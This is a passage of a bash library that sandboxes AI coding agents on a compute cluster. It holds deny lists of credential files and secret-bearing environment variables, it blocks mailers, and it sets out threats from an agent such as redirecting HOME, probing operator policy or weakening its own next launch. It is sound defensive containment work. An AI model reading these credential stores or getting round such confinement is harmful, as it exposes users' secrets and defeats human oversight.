#! /bin/bash --
# sandbox-lib.sh — Core sandbox library (backend-agnostic)
#
# Sourced by sandbox-exec.sh, sbatch-sandbox.sh, srun-sandbox.sh.
# Reads configuration from sandbox.conf, detects the best available backend,
# and provides:
#
#   detect_backend            — sets SANDBOX_BACKEND (bwrap, firejail, or landlock)
#   validate_project_dir DIR  — checks DIR is allowed
#   backend_available         — can this backend work?
#   backend_prepare DIR       — set up the sandbox for DIR
#   backend_exec CMD...       — run CMD inside the sandbox (execs)
#   backend_dry_run CMD...    — print what would be run

set -euo pipefail

# Require bash >= 4.4 for safe empty-array expansion under set -u.
# (In bash < 4.4, "${empty_array[@]}" is an unbound variable error.)
if [[ "${BASH_VERSINFO[0]}" -lt 4 ]] || { [[ "${BASH_VERSINFO[0]}" -eq 4 && "${BASH_VERSINFO[1]}" -lt 4 ]]; }; then
    echo "Error: sandbox-lib.sh requires bash >= 4.4 (found ${BASH_VERSION})." >&2
    exit 1
fi

SANDBOX_DIR="$(cd "$(dirname "$(readlink -f "${BASH_SOURCE[0]}")")" && pwd)"

# Build list of Slurm binaries to block inside the sandbox.
# Derived from chaperon/stubs/ — any executable file whose name does NOT
# start with "_" is treated as a command to block in /usr/bin.
# This also includes common Slurm binaries that we block even without stubs.
# All Slurm communication goes through the chaperon (outside the sandbox).
_build_chaperon_blocked_binaries() {
    CHAPERON_BLOCKED_BINARIES=()
    local stubs_dir="$SANDBOX_DIR/chaperon/stubs"
    if [[ -d "$stubs_dir" ]]; then
        for stub in "$stubs_dir"/*; do
            [[ -x "$stub" ]] || continue
            local name
            name="$(basename "$stub")"
            [[ "$name" == _* ]] && continue
            CHAPERON_BLOCKED_BINARIES+=("$name")
        done
    fi
    # salloc and sattach now have proper stubs and are picked up automatically above.
}

# Resolve HOME from the password database, not the environment variable.
# An agent (or user config) could export HOME=/tmp/evil before the sandbox
# starts, redirecting all home-relative paths.  getent passwd is authoritative.
HOME="$(getent passwd "$(id -un)" 2>/dev/null | cut -d: -f6)" || true
if [[ -z "$HOME" ]]; then
    # Fallback: the ~ expansion uses the passwd entry, not $HOME.
    HOME="$(cd ~ && pwd)"
fi
export HOME

# User data directory — user-owned config, temp data.
# Separate from SANDBOX_DIR (script location) so that an admin-owned install
# at e.g. /app/lib/agent-sandbox/ can coexist with per-user customization.
# Agent-specific paths (e.g., .claude, .codex, .gemini) are managed by
# agent profiles in agents/<name>/.
_USER_DATA_DIR="${HOME}/.config/agent-sandbox"
mkdir -p "$_USER_DATA_DIR"

SANDBOX_CONF="${SANDBOX_CONF:-$_USER_DATA_DIR/sandbox.conf}"

# ── Defaults (overridden by sandbox.conf) ───────────────────────

ALLOWED_PROJECT_PARENTS=("/fh/fast" "/fh/scratch" "$HOME")

READONLY_MOUNTS=(
    "/usr" "/lib" "/lib64" "/bin" "/sbin" "/etc"
    "/app"
)

HOME_READONLY=(
    ".bashrc" ".bash_profile" ".profile"
    ".zshrc" ".zprofile"
    ".inputrc"
    ".vimrc" ".vim"
    ".tmux.conf"
    ".dircolors"
    ".pythonrc"
    ".linuxbrew"
    ".local/bin"
    ".local/share/jupyter"
    "micromamba"
    ".condarc"
    ".mambarc"
    # Per-agent read-only entries (e.g. ".aider.conf.yml") are added
    # automatically by _apply_agent_profiles() from each enabled
    # agent's config.conf. See ENABLED_AGENTS below.
)

HOME_WRITABLE=(
    ".cache/uv"
    # Per-agent state/credential entries (e.g. ".claude", ".codex",
    # ".config/opencode") are added automatically by
    # _apply_agent_profiles() from each enabled agent's config.conf.
    # See ENABLED_AGENTS below. Missing entries are auto-created by
    # _ensure_writable_home_dirs so first-run in-sandbox auth works
    # without prior setup.
)

# Files in $HOME whose CONTENT is read from the host but seeded into
# the per-session tmpfs $HOME as a writable copy. Lets tools that
# write to dotfiles (gh auth setup-git, IDE git plugins, git config
# --global) work inside the sandbox without weakening isolation —
# writes land in the tmpfs and are discarded on sandbox exit, so the
# real host file is never modified.
#
# Conflict rule: an entry in HOME_SEEDED_FILES wins over the same
# entry in HOME_READONLY (the read-only mount is skipped).
#
# Backend support:
#   bwrap    — full support via --file FD DEST
#   firejail — full support via --private-home= (copy into tmpfs $HOME)
#   landlock — degrades to read-only with a warning (no mount namespace)
HOME_SEEDED_FILES=(
    ".gitconfig"
)

# Agent profiles in agents/<name>/ to enable. Each enabled agent
# contributes its declared writable/readable/blocked paths (from
# agents/<name>/config.conf) to the sandbox surface, and its
# overlay.sh runs to merge AGENTS.md / settings into a sandbox config
# dir. Adding a name with no matching agents/<name>/ directory is
# silently ignored. Adding an agent expands the writable surface to
# whatever its config.conf declares — only enable agents you actually
# use, so e.g. ~/.pi or ~/.config/opencode (which could be unrelated
# user data) don't become writable for users who don't run those
# agents. Available profiles not enabled by default: aider, opencode,
# pi (uncomment "ENABLED_AGENTS+=(...)" in sandbox.conf to enable).
ENABLED_AGENTS=("claude" "codex" "gemini")

# Home access mode:
#   tmpwrite   — (default) tmpfs HOME, selective mounts, writable tmpfs (ephemeral writes, lost on exit)
#   restricted — like tmpwrite but tmpfs is read-only (strictest)
#   read       — full real HOME readable; .ssh/.aws/.gnupg still hidden
#   write      — full real HOME writable; .ssh/.aws/.gnupg still hidden
# Can override via env: HOME_ACCESS=read sandbox-exec.sh -- bash
HOME_ACCESS="tmpwrite"

# Credential dirs that are ALWAYS hidden regardless of HOME_ACCESS mode.
# In restricted/tmpwrite mode these are hidden unless listed in
# HOME_READONLY/HOME_WRITABLE (the tmpfs HOME only shows listed paths).
# In read/write modes they are masked unconditionally (tmpfs/blacklist).
_HOME_ALWAYS_BLOCKED=(".ssh" ".aws" ".gnupg")

# Further credential stores (dirs or files) hidden in read/write modes.
# In tmpwrite/restricted mode they are already invisible unless listed.
# To keep that mode's opt-in semantics, an entry listed VERBATIM in
# HOME_READONLY / HOME_WRITABLE / HOME_SEEDED_FILES (e.g. the shipped
# `".config/gh"` example) stays visible in read/write mode as well;
# everything else is masked (bwrap: tmpfs over dirs, /dev/null over
# files; firejail: blacklist; landlock cannot hide — it warns).
# Not a config variable: configs can opt entries in, never shrink it.
_HOME_CREDENTIAL_PATHS=(
    ".netrc"                   # curl/wget/git HTTP basic auth
    ".git-credentials"         # git credential-store
    ".config/gh"               # GitHub CLI OAuth token (hosts.yml)
    ".config/hub"              # hub CLI token
    ".docker/config.json"      # registry auth
    ".kube"                    # kubeconfig + cached tokens
    ".config/gcloud"           # Google Cloud credentials
    ".azure"                   # Azure CLI tokens
    ".config/op"               # 1Password CLI session
    ".config/helm"             # Helm repository credentials
    ".terraform.d"             # Terraform Cloud login token
    ".vault-token"             # HashiCorp Vault token
    ".pgpass"                  # PostgreSQL passwords
    ".pypirc"                  # PyPI upload tokens
    ".cargo/credentials.toml"  # crates.io token
    ".cargo/credentials"       # crates.io token (older cargo)
)

# Emit the $HOME-relative paths to mask in HOME_ACCESS=read|write, one
# per line: every _HOME_ALWAYS_BLOCKED entry, plus each
# _HOME_CREDENTIAL_PATHS entry not explicitly opted in (see above).
_home_blocked_paths() {
    local _p _l _listed
    for _p in "${_HOME_ALWAYS_BLOCKED[@]}"; do
        printf '%s\n' "$_p"
    done
    for _p in "${_HOME_CREDENTIAL_PATHS[@]}"; do
        _listed=false
        for _l in "${HOME_READONLY[@]+"${HOME_READONLY[@]}"}" \
                  "${HOME_WRITABLE[@]+"${HOME_WRITABLE[@]}"}" \
                  "${HOME_SEEDED_FILES[@]+"${HOME_SEEDED_FILES[@]}"}"; do
            [[ "${_l%/}" == "$_p" ]] && { _listed=true; break; }
        done
        $_listed || printf '%s\n' "$_p"
    done
    return 0
}

# $HOME-relative paths that are ALWAYS read-only inside the sandbox, in
# every HOME_ACCESS mode. The sandbox's own config dir holds the user
# config (sandbox.conf / user.conf), conf.d/ and agents/ templates (all
# read on the next launch) and the per-launch filtered passwd/group
# files (.passwd-filter/, bind-mounted into OTHER running sandboxes). A
# sandbox that can write there can weaken its own next launch.
# Not a config variable: nothing inside the sandbox legitimately writes
# here (all writers run host-side, before the sandbox starts). Backends
# apply it AFTER every writable bind/grant (HOME_WRITABLE, project dir,
# EXTRA_WRITABLE_PATHS), so a writable ancestor cannot re-expose it.
_HOME_ALWAYS_READONLY=(".config/agent-sandbox")

# _home_always_readonly_targets PROJECT_DIR — emit the absolute host
# paths the backend must make read-only, one per line. An entry is
# emitted only when some writable grant overlaps it (HOME_ACCESS=write's
# whole $HOME, a HOME_WRITABLE entry, the project dir or an
# EXTRA_WRITABLE_PATHS entry, each compared literally and resolved);
# otherwise it is already read-only or invisible, and re-binding it
# would needlessly EXPOSE it in the tmpfs-HOME modes. For each such
# entry both the literal path and, if different, its symlink-resolved
# path are emitted (mirrors BLOCKED_FILES): the literal path covers a
# symlinked ancestor inside a writable bind, the resolved path covers a
# symlinked leaf. A leaf that is itself a symlink is not emitted
# literally (bwrap cannot mount onto a symlink destination; the
# resolved path covers access through it).
_home_always_readonly_targets() {
    local project_dir="$1" _rel _lit _res _w _wr _t _overlap
    local -a _writable=()
    [[ "${HOME_ACCESS:-}" == "write" ]] && _writable+=("$HOME")
    for _w in "${HOME_WRITABLE[@]+"${HOME_WRITABLE[@]}"}"; do
        [[ -n "$_w" ]] && _writable+=("$HOME/${_w%/}")
    done
    [[ -n "$project_dir" ]] && _writable+=("$project_dir")
    while IFS= read -r _w; do
        [[ -n "$_w" ]] && _writable+=("$_w")
    done < <(_effective_extra_writable_paths 2>/dev/null)

    for _rel in "${_HOME_ALWAYS_READONLY[@]}"; do
        _lit="$HOME/$_rel"
        [[ -e "$_lit" ]] || continue
        _res="$(readlink -f -- "$_lit" 2>/dev/null)" || _res="$_lit"
        [[ -n "$_res" ]] || _res="$_lit"
        _overlap=false
        for _w in "${_writable[@]+"${_writable[@]}"}"; do
            _wr="$(readlink -f -- "$_w" 2>/dev/null)" || _wr="$_w"
            for _t in "$_lit" "$_res"; do
                if _path_under "$_t" "$_w" || _path_under "$_w" "$_t" \
                   || { [[ -n "$_wr" ]] && { _path_under "$_t" "$_wr" || _path_under "$_wr" "$_t"; }; }; then
                    _overlap=true; break 2
                fi
            done
        done
        $_overlap || continue
        [[ -L "$_lit" ]] || printf '%s\n' "$_lit"
        [[ "$_res" != "$_lit" ]] && printf '%s\n' "$_res"
    done
    return 0
}

BLOCKED_FILES=(
    # Per-agent instruction files (e.g. ~/.claude/CLAUDE.md,
    # ~/.codex/AGENTS.md) are added automatically by
    # _apply_agent_profiles() from each enabled agent's config.conf.
    # The matching overlay.sh exports a *_CONFIG_DIR env var so the
    # agent reads the sandbox-merged copy instead.
)

EXTRA_BLOCKED_PATHS=()

EXTRA_WRITABLE_PATHS=()

# Per-project environment variables (KEY=VALUE strings) for the
# SANDBOXED COMMAND. Applied to the child only (never to the launcher
# shell, so they cannot change sandbox settings); see
# _prepare_sandbox_env for the rules. PATH is the one exception: it is
# exported host-side before the backend runs, so backend PATH prepends
# (chaperon stubs, sandbox bin) layer on top naturally.
# Use ${PATH} in values to reference the current PATH, e.g.:
#   SANDBOX_ENV+=("PATH=/my/bin:${PATH}")
# Set these in conf.d/*.conf files, guarded by _PROJECT_DIR.
SANDBOX_ENV=()

# Lmod modules to load before backend detection (e.g., newer bwrap).
# Set in sandbox.conf; used by _load_sandbox_modules().
SANDBOX_MODULES=()

# Admin deny-list: paths that must NEVER be writable, regardless of
# user config. EXTRA_WRITABLE_PATHS entries matching these (or under
# them) are stripped with a warning. Admins set this in the admin sandbox.conf.
DENIED_WRITABLE_PATHS=()

# Isolate /tmp with a private tmpfs (bwrap and firejail backends).
# Default: true. Set to false if the sandboxed process needs shared /tmp
# access (e.g., MPI shared-memory transport between ranks on the same node,
# or NCCL inter-GPU communication via /tmp sockets).
# Preserve env overrides for security booleans before setting defaults.
# Restored after config loading (but admin enforcement still wins).
_PRIVATE_TMP_OVERRIDE="${PRIVATE_TMP:-}"
_PRIVATE_IPC_OVERRIDE="${PRIVATE_IPC:-}"
_FILTER_PASSWD_OVERRIDE="${FILTER_PASSWD:-}"
_NETWORK_FILTER_MODE_OVERRIDE="${NETWORK_FILTER_MODE:-}"
_NETWORK_FILTER_FALLBACK_OVERRIDE="${NETWORK_FILTER_FALLBACK:-}"
_NETWORK_MAIL_BLOCK_OVERRIDE="${NETWORK_MAIL_BLOCK:-}"
_MOUNT_GUARD_OVERRIDE="${MOUNT_GUARD:-}"
_MOUNT_GUARD_INTERVAL_OVERRIDE="${MOUNT_GUARD_INTERVAL:-}"
_MOUNT_GUARD_REBIND_OVERRIDE="${MOUNT_GUARD_REBIND:-}"

PRIVATE_TMP=true

# IPC namespace isolation. Gives each sandbox its own SysV IPC namespace
# and a private /dev/shm. Prevents host or cross-sandbox shared memory access.
# MPI/NCCL within a single job are unaffected (all ranks share one sandbox).
# Default: true. Set to false for workloads needing host-to-sandbox shm.
PRIVATE_IPC=true

# Filter /etc/passwd inside the sandbox to prevent LDAP/AD user enumeration.
# When true, generates a minimal /etc/passwd (system UIDs < 1000 + current
# user) and overrides nsswitch.conf to use "files" only (no ldap/sss).
# bwrap: overlays /etc/passwd + /etc/nsswitch.conf via --ro-bind.
# firejail: blocks NSS daemon sockets (nscd, nslcd, sssd).
# landlock: not supported (no mount namespace).
FILTER_PASSWD=true

# ── Network filter ──────────────────────────────────────────────
#
# Default-deny outbound network policy applied to the sandbox.
# Closes the local-MTA identity-hijack class and adjacent lateral-
# movement surface. Full rationale + per-backend matrix + the fallback
# semantics live in docs/reference/network-filter.md.
#
#   NETWORK_FILTER_MODE — open | filtered | isolated  (default: filtered)
#     open:     share the host network namespace; no isolation. Legacy
#               behaviour. Use only when the workload explicitly needs
#               host-equivalent network reach AND host-side mail policy
#               already covers identity-hijack.
#     filtered: new netns + pasta helper; applies the
#               default-deny floor below plus user/admin NETWORK_BLOCKLIST
#               additions. The agent retains general outbound TCP/UDP/DNS
#               but loses the threat-class ports.
#     isolated: new netns with no network at all. DNS / pip / git inside
#               the sandbox break; use for offline-only workloads or as
#               the strictest fallback target.
#
#   NETWORK_FILTER_FALLBACK — strict | stricter | open  (default: open)
#     strict:   the requested mode must be deliverable on this host; the
#               sandbox refuses to launch otherwise.
#     stricter: fall back ONLY to a more-restrictive mode if the requested
#               mode is unavailable. Falls back loudly. If no stricter mode
#               is possible (landlock has no netns at all), refuses to
#               launch with an explicit fix-path enumeration.
#     open:     fall back to ANY available mode, preferring stricter first.
#               Will degrade loudly to host-network if no isolated mode
#               is available.
#
# Default rationale: on kernel < 5.7 hosts (common on shared HPC login
# nodes) pasta's SO_BINDTODEVICE call requires CAP_NET_RAW; without
# admin intervention (setcap cap_net_raw+ep on the pasta binary) the
# forwarding probe trips and `filtered` is unavailable. Under
# `stricter` the resolver would fall to `isolated`, breaking DNS /
# pip / git / API inside the sandbox — i.e. the sandbox effectively
# refuses to run on those hosts. `open` keeps the sandbox usable
# (loud warning, threat-class ports re-opened) instead. Sites that
# need the stronger posture should pin `stricter`/`strict` in the
# admin baseline; that pin is non-weakening per the model below.
#
# Admin enforcement: an admin baseline can pin NETWORK_FILTER_MODE and
# NETWORK_FILTER_FALLBACK; user config can request stricter values but
# cannot weaken admin-set ones (same model as PRIVATE_TMP, FILTER_PASSWD).
NETWORK_FILTER_MODE="filtered"
NETWORK_FILTER_FALLBACK="open"

# ── Mail-block layer (NETWORK_MAIL_BLOCK) ────────────────────────
#
# Defense-in-depth above NETWORK_FILTER_MODE's port-level SMTP block.
# When active, the launcher bind-mounts a universal stub
# (tools/mail-block/mail-block-stub.sh) over every canonical mailer
# path that exists on the host and prepends a symlink farm of the same
# names to PATH. Any invocation of `sendmail`, `mail`, `mutt`, …
# prints a deterrent message and exits 77 (sysexits EX_NOPERM). The
# stub catches the syscall (execve); the network filter still catches
# application-level dialers (smtplib, curl smtp://, nc) at the netns
# edge — two reinforcing layers, evaluated CONFIG > NETWORK so the
# agent learns the policy in human-readable terms before the kernel
# drops the connection.
#
# Values: auto | on | off
#   off:  do nothing (escape hatch for sites that legitimately need
#         the canonical mailer binaries visible — rare; the v0.10.0
#         filter already breaks them at the socket layer).
#   auto: (default) on whenever the configured NETWORK_FILTER_MODE OR
#         the resolved one is anything other than `open` (strictest-
#         of-both). Disengages only when BOTH are open. Tracks user
#         intent, so a fallback that weakens the network filter from
#         `filtered` to `open` does NOT silently disable this layer.
#   on:   always on regardless of NETWORK_FILTER_MODE.
#
# Admin enforcement: admin pin uses the same "user can only request
# a stricter value" model as NETWORK_FILTER_MODE; strictness ordering
# off < auto < on.
NETWORK_MAIL_BLOCK="auto"

# Sentinel for any future "always-on, not user-removable" floor
# entries. Currently empty — the full identity-bound exfil + lateral-
# movement surface lives in `sandbox.conf::NETWORK_BLOCKLIST` so an
# operator editing their config sees the policy and can comment-out
# entries that don't apply to their deployment. See
# docs/reference/network-filter.md for the rationale + the full
# enumerated default set.
#
# Pattern syntax (when entries do live here): host[:port] | CIDR[:port]
# | port | "*.suffix" wildcard | "*" deny-all.
_NETWORK_BLOCKLIST_DEFAULTS=(
)

# User/admin block extensions. Format identical to the floor above.
# Each entry is appended; the floor cannot be removed via this list.
# Wildcard patterns (`*.example.com`, `*.example.com:443`) are supported
# under bash glob semantics. CIDR ranges (`10.0.0.0/8[:port]`) and bare
# ports (`853`) are also accepted.
NETWORK_BLOCKLIST=()

# Exception list — entries that carve a hole in the blocklist using
# the precedence model documented in docs/reference/network-filter.md.
# Format identical to NETWORK_BLOCKLIST. An exception applies when a
# more-specific entry here matches a candidate destination that an
# enclosing wildcard / CIDR / bare-port entry in NETWORK_BLOCKLIST
# would otherwise block.
#
# Examples:
#   NETWORK_BLOCKLIST+=("*.amazonaws.com")
#   NETWORK_BLOCKLIST_EXCEPT+=("s3.amazonaws.com")
#     → s3.amazonaws.com allowed; *.amazonaws.com still blocked.
#
#   NETWORK_BLOCKLIST+=("*")
#   NETWORK_BLOCKLIST_EXCEPT+=("github.com" "api.openai.com")
#     → implicit-allowlist idiom: block everything except the named
#       hosts (deny-by-default).
#
# Admin precedence: an admin-set NETWORK_BLOCKLIST entry CANNOT be
# overridden by a user NETWORK_BLOCKLIST_EXCEPT — the user's entry is
# stripped at config-load with a loud warning. The admin can carve
# their own exceptions in their own NETWORK_BLOCKLIST_EXCEPT.
NETWORK_BLOCKLIST_EXCEPT=()

# Bind host /dev into the sandbox instead of bwrap's minimal devtmpfs.
# DEPRECATED: kept as a kernel-aware shim. On kernel < 5.4 it appends
# /dev/pts to DEVICES (the historical pty workaround); on kernel >= 5.4
# it is a logged no-op (binding host /dev/pts on those kernels shadows
# bwrap's auto-mounted user-ns devpts and silently breaks tmux/script
# pty allocation). Use DEVICES (below) for targeted passthrough — that
# mechanism is admin-blacklist-aware whereas BIND_DEV_PTS=true used to
# bypass any such check. See docs/reference/device-passthrough.md for the migration.
BIND_DEV_PTS=false

# Device nodes to expose inside the sandbox (bwrap only).
#
# Each entry is bind-mounted via `bwrap --dev-bind PATH PATH` after
# `bwrap --dev /dev` has set up the minimal devtmpfs. Glob patterns are
# expanded against the host /dev at sandbox spawn time — entries that
# match nothing are silently dropped, so the NVIDIA defaults are a safe
# no-op on CPU-only nodes.
#
# DEVICES_BLACKLIST is enforced after expansion: any resolved path
# matching a blacklist glob is dropped with a stderr notice. Admins set
# the blacklist in the admin sandbox.conf; users cannot remove
# admin-set entries (same model as BLOCKED_FILES).
#
# To customize: edit DEVICES in ~/.config/agent-sandbox/sandbox.conf, or
# add `DEVICES+=(/dev/something)` from a conf.d/ overlay.
#
# Defaults expose only NVIDIA driver nodes (the recurring HPC use case).
# Extend for AMD/Intel/sound/DRI as needed.
DEVICES=(
    /dev/nvidia*
    /dev/nvidia-uvm
    /dev/nvidia-uvm-tools
    /dev/nvidia-modeset
    /dev/nvidiactl
)
# Snapshot of the built-in list: the non-bwrap warning below fires only
# when a config actually changed DEVICES, not for the shipped defaults.
_DEFAULT_DEVICES=("${DEVICES[@]}")

# Devices that may NEVER be bind-mounted, even when listed in DEVICES.
# Admin-enforceable: when an admin sandbox.conf is present, its
# DEVICES_BLACKLIST is locked in (users add but cannot remove). Without
# an admin install these defaults are the safety baseline.
#
# Rationale per entry:
#   /dev/mem, /dev/kmem, /dev/port — direct kernel-memory access
#   /dev/pts                       — two reasons to keep it out:
#                                    (a) TIOCSTI keystroke injection
#                                    on kernel < 6.2 (Fred Hutch gizmo:
#                                    5.4, the practical risk this list
#                                    closes); (b) on kernel >= 5.4
#                                    binding host /dev/pts shadows
#                                    bwrap's auto-mounted devpts with
#                                    ptmxmode=000 and breaks tmux pty
#                                    allocation. Both reasons argue for
#                                    blacklisting by default.
#   /dev/sd*, /dev/nvme*, /dev/loop* — raw block devices: filesystem
#                                      bypass, host-data exfiltration
DEVICES_BLACKLIST=(
    /dev/mem
    /dev/kmem
    /dev/port
    /dev/pts
    /dev/sd*
    /dev/nvme*
    /dev/loop*
)

# Suppress the startup banner. Set to true to hide the one-line message
# showing backend, project dir, and home access mode.
SANDBOX_QUIET=false

# Backend selection. Empty means auto-detect (bwrap > firejail > landlock).
# Can be overridden by --backend flag, SANDBOX_BACKEND env, or config file.
# Preserve any value from env/CLI before setting the default — the override
# is restored after config loading (see _SANDBOX_BACKEND_OVERRIDE below).
SANDBOX_BACKEND="${SANDBOX_BACKEND:-}"

# Process limit (defense-in-depth against fork bombs). Empty = no limit.
# Sets RLIMIT_NPROC via ulimit -u / firejail --rlimit-nproc.
# Note: counts per-UID system-wide, not per-sandbox. Admin cgroups with
# pids.max are the primary defense; this is a supplemental safeguard.
SANDBOX_NPROC_LIMIT=""

# Mount guard (bwrap/firejail). A bind mount can vanish from a RUNNING
# sandbox: the kernel detaches every mount on a path that is renamed or
# unlinked from another mount namespace, and an NFS client that finds a
# cached directory stale detaches every mount at or below it
# (d_invalidate). A lost read-only overlay or mask fails OPEN. A
# host-side watcher compares the sandbox's /proc/<pid>/mountinfo with the
# protective mounts the backend set up, every MOUNT_GUARD_INTERVAL
# seconds, and reports any loss on the launching terminal (plus syslog
# and tmux, when available):
#   repair — (default) put a lost read-only overlay or mask back in the
#          running sandbox (bwrap: same kind of mount, same path, source
#          verified; see backends/mount-repair.py) and report it; when
#          that is impossible or unsafe (firejail, an old kernel, a
#          symlink at the path), report as warn does. With
#          MOUNT_GUARD_REBIND (default true) a lost writable or
#          read-only bind of a path onto itself is re-bound too, parents
#          before children, with the mount options it had.
#   kill — terminate the sandbox when a loss exposes a
#          protected path (a masked file/dir becomes visible, or a
#          read-only overlay inside a writable host mount becomes
#          writable); other losses are reported only.
#   warn — report every loss, never terminate or repair.
#   off  — no watcher.
# Harden-only under an admin pin (off < warn < repair < kill).
MOUNT_GUARD="repair"
MOUNT_GUARD_INTERVAL=5
# Re-bind lost writable binds (the project dir) and the binds nested
# below them, not only leaf masks and read-only overlays. On by default:
# the alternative is a project that is read-only until the sandbox is
# restarted, and the bind comes back exactly as the backend set it up
# (see §Mount guard in sandbox-lib.sh). false = report such losses only.
MOUNT_GUARD_REBIND=true

# Codex's own sandbox (agents/codex/overlay.sh). Codex runs every command in
# a bubblewrap sandbox of its own, which cannot start inside this sandbox
# (no mount(2) under seccomp). The overlay adjusts the sandbox-private copy
# of ~/.codex/config.toml, never the real file:
#   auto     (default) Codex's Landlock sandbox where the host has Landlock
#            (kernel 5.13+) and the backend is bwrap or firejail, otherwise
#            sandbox_mode = "danger-full-access" (Codex's sandbox off)
#   landlock features.use_legacy_landlock = true
#   off      sandbox_mode = "danger-full-access"
#   keep     leave config.toml as the user wrote it
# Codex is then confined by this sandbox alone, which is unchanged.
CODEX_INNER_SANDBOX=auto

# Claude Code's own sandbox (agents/claude/overlay.sh). Claude Code can
# run its Bash commands in a bubblewrap sandbox of its own
# (`sandbox.enabled` in its settings), which cannot start in here for
# the same reason as Codex's: no mount(2) under seccomp (#103). The
# overlay edits the sandbox-private merged settings.json, never the real
# ~/.claude/settings.json:
#   auto     (default) sandbox.enabled = false, unless ALLOW_NESTED_SANDBOX
#            makes Claude's sandbox able to start (bwrap backend)
#   off      sandbox.enabled = false
#   keep     leave sandbox.enabled as the user wrote it
# Claude is then confined by this sandbox alone, which is unchanged.
CLAUDE_INNER_SANDBOX=auto

# Nested sandboxes (bwrap backend only; opt-in, loosens seccomp). When
# true, the seccomp filter no longer denies mount, umount2 and pivot_root,
# which is what a bubblewrap started INSIDE the sandbox needs (Claude
# Code's and Codex's own sandboxes). The new mount API stays denied, and
# the mounts this sandbox set up stay locked against the nested process
# (see docs/reference/security.md). Set in user.conf or conf.d only: an
# environment variable is ignored, and an admin `false` is a pin the
# user cannot undo. Takes effect at launch; `reload` reports a change as
# a restart. No effect with the firejail and landlock backends (warned).
ALLOW_NESTED_SANDBOX=false

# Landlock ABI floor (landlock backend only). Empty means "use the
# helper's defaults" — see backends/landlock-sandbox.py
# DEFAULT_REQUIRED_ABI (currently 3) and the --hard-requirement flag
# (default true). Set to a digit to override the floor; set the boolean
# to true/false to override the start/refuse behavior.
LANDLOCK_REQUIRED_ABI="${LANDLOCK_REQUIRED_ABI:-}"
LANDLOCK_HARD_REQUIREMENT="${LANDLOCK_HARD_REQUIREMENT:-}"

# Silence per-agent credential/path warnings emitted at startup. List
# agent names (matching agents/<name>/ directories) or "all" to disable
# every agent warning. Configurable via sandbox.conf.
SUPPRESS_AGENT_WARNINGS=()

BLOCKED_ENV_VARS=(
    # Specific names NOT caught by BLOCKED_ENV_PATTERNS globs.
    # Names like GITHUB_TOKEN, OPENAI_API_KEY, AWS_*, AZURE_*, SSH_*, etc.
    # are already matched by patterns — no need to list them here.
    "GITHUB_PAT"
    # Cloud & service credentials
    "ST_AUTH" "SW2_URL"
    # Database credentials
    "DATABASE_URL" "PGPASSWORD" "MYSQL_PWD" "MONGO_URI"
    "REDIS_URL"
    # Google service account
    "GOOGLE_APPLICATION_CREDENTIALS"
    # Personal / email
    "MUTT_EMAIL_ADDRESS" "MUTT_REALNAME" "MUTT_SMTP_URL"
    # Session / system info
    "KRB5CCNAME"
    "SLURM_CONF" "SLURM_CONFIG_DIR"
    "DBUS_SESSION_BUS_ADDRESS" "OLDPWD"
    "TMUX" "TMUX_PANE"
    # Note: vars matching BLOCKED_ENV_PATTERNS globs (SSH_*, *_TOKEN,
    # *_SECRET, *_PASSWORD, *_API_KEY, *_CREDENTIAL, *_SECRET_KEY,
    # *_PRIVATE_KEY, AWS_*, AMAZON_*, EC2_*, AZURE_*, MSAL_*, GCP_*,
    # VAULT_*, DOCKER_*, CI_*, etc.) are blocked automatically — do
    # not duplicate them here.
)

# Sandbox-SETTING env vars to hide from the sandboxed environment (#75).
# These configure the sandbox/chaperon HOST-side and have no consumer
# inside: forwarding them is pure reconnaissance surface (an agent
# reading its operator's logging/scoping policy). Scrubbed AFTER the
# intentional SANDBOX_* markers are set, with no ALLOWED_ENV_VARS
# exemption — the list is admin-enforced (users/projects can ADD
# entries, never remove them). Slurm re-entry is unaffected: the
# compute-node sandbox-exec.sh re-reads config, and the chaperon
# receives these per-invocation (not via the sandbox environment).
#
# The intentional markers (SANDBOX_ACTIVE, SANDBOX_BACKEND,
# SANDBOX_PROJECT_DIR, _CHAPERON_FIFO_DIR) are NOT listed. Admins may
# add SANDBOX_BACKEND to cut backend recon; hiding SANDBOX_PROJECT_DIR
# or _CHAPERON_FIFO_DIR breaks in-sandbox Slurm re-entry / chaperon
# RPC, and hiding SANDBOX_ACTIVE removes the agent's "am I sandboxed"
# signal — technically allowed, but know what you are turning off.
HIDE_FROM_SANDBOX=(
    "SLURM_SCOPE"
    "CHAPERON_LOG_LEVEL"
    "CHAPERON_LOG_RETAIN_DAYS"
    "SANDBOX_QUIET"
    "HOME_ACCESS"
    "SANDBOX_NPROC_LIMIT"
    "SANDBOX_CONF"
)
# Built-in floor, snapshotted before any config layer runs. Not a config
# variable (configs cannot name it), so it survives `HIDE_FROM_SANDBOX=()`
# in user config or conf.d even when no admin baseline exists:
# _hide_from_sandbox_names always emits floor ∪ HIDE_FROM_SANDBOX.
# Mirrors the _NETWORK_BLOCKLIST_DEFAULTS floor pattern.
_HIDE_FROM_SANDBOX_DEFAULTS=("${HIDE_FROM_SANDBOX[@]}")

# Credential-pattern globs: block env vars matching common credential naming
# conventions. Configurable via sandbox.conf / user.conf (admin-enforced).
# To let a specific variable through, add it to ALLOWED_ENV_VARS.
#
# Cloud-provider wildcards (AWS_*, AMAZON_*, EC2_*, MSAL_*, VAULT_*) borrow
# the broad-prefix approach from bindsch/scode (scode:113-158); see
# https://github.com/bindsch/scode for the upstream policy.  Using prefixes
# instead of per-name entries closes the long tail of provider env vars
# (AWS_SECRET_ACCESS_KEY, AWS_PROFILE, AWS_DEFAULT_REGION, MSAL_CACHE_PATH,
# VAULT_ADDR, …) without requiring per-key opt-in.
BLOCKED_ENV_PATTERNS=(
    "SSH_*"
    "*_TOKEN"  "*_SECRET"  "*_PASSWORD"  "*_CREDENTIAL"  "*_CREDENTIALS"
    "*_API_KEY"  "*_SECRET_KEY"  "*_PRIVATE_KEY"
    # AWS / Amazon (scode:117 — full-prefix sweep for the long tail
    # beyond AWS_ACCESS_KEY_ID and AWS_SESSION_TOKEN)
    "AWS_*"  "AMAZON_*"  "EC2_*"
    # Azure / Microsoft auth library
    "AZURE_*"  "MSAL_*"
    # Google Cloud Platform
    "GCP_*"  "GCLOUD_*"  "GOOGLE_CLOUD_*"
    # HashiCorp Vault — VAULT_TOKEN already caught by *_TOKEN; this
    # also blocks VAULT_ADDR/VAULT_NAMESPACE which leak server topology.
    "VAULT_*"
    # Kubernetes — KUBECONFIG points at a file holding cluster
    # credentials/tokens; KUBE_* sweeps KUBE_TOKEN/KUBE_BEARER_TOKEN etc.
    "KUBECONFIG"  "KUBE_*"
